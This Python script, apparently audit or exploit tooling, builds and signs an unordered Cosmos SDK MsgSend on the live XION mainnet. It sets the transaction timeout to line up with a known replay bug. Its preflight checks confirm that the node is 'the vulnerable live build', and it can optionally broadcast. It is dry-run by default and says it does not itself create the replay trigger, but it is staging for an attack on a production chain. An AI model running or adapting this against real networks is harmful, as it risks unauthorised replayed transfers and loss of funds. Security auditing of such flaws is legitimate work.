#!/usr/bin/env python3
"""Build and sign a Cosmos SDK SIGN_MODE_DIRECT unordered bank MsgSend on XION.

Chain-native signed-transaction script (pure Python stdlib; no external packages).
The signing key is read ONLY from env XION_PRIVATE_KEY (64 hex chars, no 0x) and
is never written or printed. DRY-RUN is the default; --broadcast additionally
requires CONFIRM_BROADCAST=YES after the live chain preflight checks pass.

This signs a NEW unordered tx whose timeout is explicit. Signing it does not
create the replay trigger: the replay bug needs a block whose exact nanosecond
time equals timeout_timestamp after an earlier execution. The script reports the
live delta; it does not claim the gate is met.
"""
import argparse
import base64
import hashlib
import hmac
import json
import os
import sys
import urllib.parse
import urllib.request

DEFAULT_RPC = "https://rpc.xion-mainnet-1.burnt.com"
DEFAULT_REST = "https://api.xion-mainnet-1.burnt.com"
DEFAULT_CHAIN_ID = "xion-mainnet-1"
EXPECTED_APP = "v34.0.0-sec"
EXPECTED_SDK = "v0.55.2-rc1-xion.1"
P = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEFFFFFC2F
N = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141
GX = 0x79BE667EF9DCBBAC55A06295CE870B07029BFCDB2DCE28D959F2815B16F81798
GY = 0x483ADA7726A3C4655DA4FBFC0E1108A8FD17B448A68554199C47D08FFB10D4B8
BECH32_CHARSET = "qpzry9x8gf2tvdw0s3jn54khce6mua7l"


def http_json(url, data=None, timeout=20):
    req = urllib.request.Request(
        url,
        data=None if data is None else json.dumps(data).encode(),
        headers={"Content-Type": "application/json", "User-Agent": "xion-audit-dryrun/1.0"},
        method="GET" if data is None else "POST",
    )
    with urllib.request.urlopen(req, timeout=timeout) as r:
        return json.loads(r.read().decode())


def rpc(url, method, params=None):
    out = http_json(url, {"jsonrpc": "2.0", "id": 1, "method": method, "params": params or []})
    if "error" in out:
        raise RuntimeError(out["error"])
    return out["result"]


# ---- secp256k1 (affine, deterministic RFC6979) ----
def point_add(a, b):
    if a is None:
        return b
    if b is None:
        return a
    x1, y1 = a
    x2, y2 = b
    if x1 == x2 and (y1 + y2) % P == 0:
        return None
    if a == b:
        lam = (3 * x1 * x1) * pow(2 * y1, P - 2, P) % P
    else:
        lam = (y2 - y1) * pow((x2 - x1) % P, P - 2, P) % P
    x3 = (lam * lam - x1 - x2) % P
    y3 = (lam * (x1 - x3) - y1) % P
    return (x3, y3)


def scalar_mul(k, pt=(GX, GY)):
    r = None
    q = pt
    while k:
        if k & 1:
            r = point_add(r, q)
        q = point_add(q, q)
        k >>= 1
    return r


def pubkey_compressed(priv_int):
    x, y = scalar_mul(priv_int)
    return bytes([2 + (y & 1)]) + x.to_bytes(32, "big")


def rfc6979_k(priv_int, msg_hash):
    x = priv_int.to_bytes(32, "big")
    h1 = msg_hash
    v = b"\x01" * 32
    k = b"\x00" * 32
    k = hmac.new(k, v + b"\x00" + x + h1, hashlib.sha256).digest()
    v = hmac.new(k, v, hashlib.sha256).digest()
    k = hmac.new(k, v + b"\x01" + x + h1, hashlib.sha256).digest()
    v = hmac.new(k, v, hashlib.sha256).digest()
    while True:
        v = hmac.new(k, v, hashlib.sha256).digest()
        cand = int.from_bytes(v, "big")
        if 1 <= cand < N:
            return cand
        k = hmac.new(k, v + b"\x00", hashlib.sha256).digest()
        v = hmac.new(k, v, hashlib.sha256).digest()


def sign_sha256(priv_int, msg_hash):
    k = rfc6979_k(priv_int, msg_hash)
    pt = scalar_mul(k)
    r = pt[0] % N
    z = int.from_bytes(msg_hash, "big")
    s = (pow(k, N - 2, N) * (z + r * priv_int)) % N
    if s > N // 2:
        s = N - s
    return r.to_bytes(32, "big") + s.to_bytes(32, "big")


# ---- bech32 ----
def bech32_polymod(values):
    chk = 1
    gen = [0x3B6A57B2, 0x26508E6D, 0x1EA119FA, 0x3D4233DD, 0x2A1462B3]
    for v in values:
        top = chk >> 25
        chk = ((chk & 0x1FFFFFF) << 5) ^ v
        for i in range(5):
            if (top >> i) & 1:
                chk ^= gen[i]
    return chk


def bech32_hrp_expand(hrp):
    return [ord(x) >> 5 for x in hrp] + [0] + [ord(x) & 31 for x in hrp]


def convertbits(data, frombits, tobits, pad=True):
    acc = 0
    bits = 0
    ret = []
    maxv = (1 << tobits) - 1
    for value in data:
        if value < 0 or value >> frombits:
            raise ValueError("bad convertbits")
        acc = (acc << frombits) | value
        bits += frombits
        while bits >= tobits:
            bits -= tobits
            ret.append((acc >> bits) & maxv)
    if pad:
        if bits:
            ret.append((acc << (tobits - bits)) & maxv)
    elif bits >= frombits or ((acc << (tobits - bits)) & maxv):
        raise ValueError("bad padding")
    return ret


def bech32_encode(hrp, data):
    values = bech32_hrp_expand(hrp) + data
    polymod = bech32_polymod(values + [0, 0, 0, 0, 0, 0]) ^ 1
    checksum = [(polymod >> 5 * (5 - i)) & 31 for i in range(6)]
    return hrp + "1" + "".join(BECH32_CHARSET[d] for d in data + checksum)


def address_from_priv(priv_int):
    pub = pubkey_compressed(priv_int)
    h = hashlib.new("ripemd160", hashlib.sha256(pub).digest()).digest()
    return bech32_encode("xion", convertbits(h, 8, 5, True))


# ---- protobuf helpers ----
def varint(n):
    out = bytearray()
    while True:
        b = n & 0x7F
        n >>= 7
        if n:
            out.append(b | 0x80)
        else:
            out.append(b)
            return bytes(out)


def key(field, wire):
    return varint((field << 3) | wire)


def f_varint(field, val):
    return key(field, 0) + varint(val)


def f_bytes(field, val):
    return key(field, 2) + varint(len(val)) + val


def f_string(field, val):
    return f_bytes(field, val.encode())


def any_msg(type_url, value):
    return f_string(1, type_url) + f_bytes(2, value)


def coin(denom, amount_str):
    return f_string(1, denom) + f_string(2, str(amount_str))


def timestamp(sec, nanos):
    out = b""
    if sec:
        out += f_varint(1, sec)
    if nanos:
        out += f_varint(2, nanos)
    return out


def parse_block_ts(iso):
    import datetime
    s = iso.rstrip("Z")
    if "." in s:
        whole, frac = s.split(".", 1)
        ns = int((frac + "000000000")[:9])
    else:
        whole, ns = s, 0
    dt = datetime.datetime.strptime(whole, "%Y-%m-%dT%H:%M:%S").replace(tzinfo=datetime.timezone.utc)
    return (int(dt.timestamp()), ns)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--broadcast", action="store_true", help="broadcast signed tx (requires CONFIRM_BROADCAST=YES)")
    ap.add_argument("--to", required=True, help="recipient bech32 xion address")
    ap.add_argument("--amount", default="1", help="amount in uxion (integer)")
    ap.add_argument("--timeout-sec", type=int, required=True, help="unix seconds of timeout_timestamp")
    ap.add_argument("--timeout-nanos", type=int, default=0, help="nanoseconds component (0..999999999)")
    ap.add_argument("--fee", default=os.environ.get("XION_FEE_UXION", "10000"), help="fee in uxion")
    ap.add_argument("--gas", type=int, default=int(os.environ.get("XION_GAS_LIMIT", "300000")))
    ap.add_argument("--memo", default="unordered-tx")
    ap.add_argument("--rpc-url", default=os.environ.get("XION_RPC_URL", DEFAULT_RPC))
    ap.add_argument("--rest-url", default=os.environ.get("XION_REST_URL", DEFAULT_REST))
    args = ap.parse_args()

    pk_hex = os.environ.get("XION_PRIVATE_KEY", "")
    if not pk_hex:
        print("ABORT: set XION_PRIVATE_KEY (64 hex chars) in env; no key is read from files")
        return 2
    try:
        priv = int(pk_hex, 16)
    except Exception:
        print("ABORT: XION_PRIVATE_KEY is not valid hex")
        return 2
    if not (1 <= priv < N):
        print("ABORT: private key out of secp256k1 range")
        return 2
    if args.timeout_nanos < 0 or args.timeout_nanos >= 1_000_000_000:
        print("ABORT: timeout-nanos must be 0..999999999")
        return 2

    status = rpc(args.rpc_url, "status")
    chain_id = status["node_info"]["network"]
    if chain_id != DEFAULT_CHAIN_ID:
        print(f"ABORT: chain-id={chain_id}, expected {DEFAULT_CHAIN_ID}")
        return 3
    sync = status["sync_info"]
    if sync.get("catching_up"):
        print("ABORT: node catching up")
        return 3
    ni = http_json(args.rest_url + "/cosmos/base/tendermint/v1beta1/node_info")
    app = ni.get("application_version", {})
    if app.get("version") != EXPECTED_APP or app.get("cosmos_sdk_version") != EXPECTED_SDK:
        print(f"ABORT: node build {app.get('version')}/{app.get('cosmos_sdk_version')} not the vulnerable live build")
        return 4
    plan = http_json(args.rest_url + "/cosmos/upgrade/v1beta1/current_plan")
    if plan.get("plan") is not None:
        print(f"ABORT: upgrade plan scheduled: {plan}")
        return 4

    sender = address_from_priv(priv)
    # Query account number; a missing account means it cannot pay fees on-chain.
    acct_num = 0
    try:
        q = http_json(args.rest_url + "/cosmos/auth/v1beta1/accounts/" + urllib.parse.quote(sender))
        acc = q.get("account")
        if acc is None:
            print(f"WARN: account {sender} not found; building with account_number=0 (tx will fail if unfunded)")
        else:
            # handle EthAccount / BaseAccount / AbstractAccount wrappers
            base = acc.get("base_account", acc)
            acct_num = int(base.get("account_number", 0))
            print(f"account={sender} account_number={acct_num}")
    except Exception as e:
        print(f"WARN: account lookup failed ({e}); using account_number=0")

    msg_send = f_string(1, sender) + f_string(2, args.to) + f_bytes(3, coin("uxion", args.amount))
    tx_body = f_bytes(1, any_msg("/cosmos.bank.v1beta1.MsgSend", msg_send))
    if args.memo:
        tx_body += f_string(2, args.memo)
    tx_body += f_varint(4, 1)  # unordered = true
    tx_body += f_bytes(5, timestamp(args.timeout_sec, args.timeout_nanos))

    pub = pubkey_compressed(priv)
    pub_any = any_msg("/cosmos.crypto.secp256k1.PubKey", f_bytes(1, pub))
    mode_info = f_bytes(1, f_varint(1, 1))  # Single {mode: SIGN_MODE_DIRECT=1}
    signer_info = f_bytes(1, pub_any) + f_bytes(2, mode_info) + f_varint(3, 0)
    fee_msg = f_bytes(1, coin("uxion", args.fee)) + f_varint(2, args.gas)
    auth_info = f_bytes(1, signer_info) + f_bytes(2, fee_msg)

    sign_doc = (
        f_bytes(1, tx_body)
        + f_bytes(2, auth_info)
        + f_string(3, chain_id)
        + f_varint(4, acct_num)
    )
    sig = sign_sha256(priv, hashlib.sha256(sign_doc).digest())
    tx_raw = f_bytes(1, tx_body) + f_bytes(2, auth_info) + f_bytes(3, sig)
    tx_b64 = base64.b64encode(tx_raw).decode()
    print(f"chain_id={chain_id} sender={sender} to={args.to} amount={args.amount}uxion fee={args.fee}uxion gas={args.gas}")
    print(f"unordered=true timeout={args.timeout_sec}.{args.timeout_nanos:09d} account_number={acct_num}")
    print(f"tx_bytes_b64={tx_b64}")

    lt = parse_block_ts(sync["latest_block_time"])
    to_ts = (args.timeout_sec, args.timeout_nanos)
    if to_ts < lt:
        print("ABORT: timeout_timestamp is already in the past")
        return 6
    if to_ts == lt:
        print("ABORT: timeout equals latest committed block time; equality block already passed")
        return 6
    delta_ns = (to_ts[0] - lt[0]) * 1_000_000_000 + (to_ts[1] - lt[1])
    print(f"latest_block_time={sync['latest_block_time']} timeout_minus_latest_ns={delta_ns}")
    print("REMINDER: signing this tx does not manufacture the exact block-time equality gate.")

    if args.broadcast:
        if os.environ.get("CONFIRM_BROADCAST") != "YES":
            print("ABORT: --broadcast requires CONFIRM_BROADCAST=YES")
            return 7
        try:
            out = http_json(
                args.rest_url + "/cosmos/tx/v1beta1/txs",
                {"tx_bytes": tx_b64, "mode": "BROADCAST_MODE_SYNC"},
                timeout=25,
            )
            print(json.dumps(out, indent=1))
            return 0
        except Exception as e:
            print(f"BROADCAST FAILED/REJECTED: {e}")
            return 8
    print("DRY-RUN COMPLETE: no transaction broadcast.")
    return 0


if __name__ == "__main__":
    sys.exit(main())
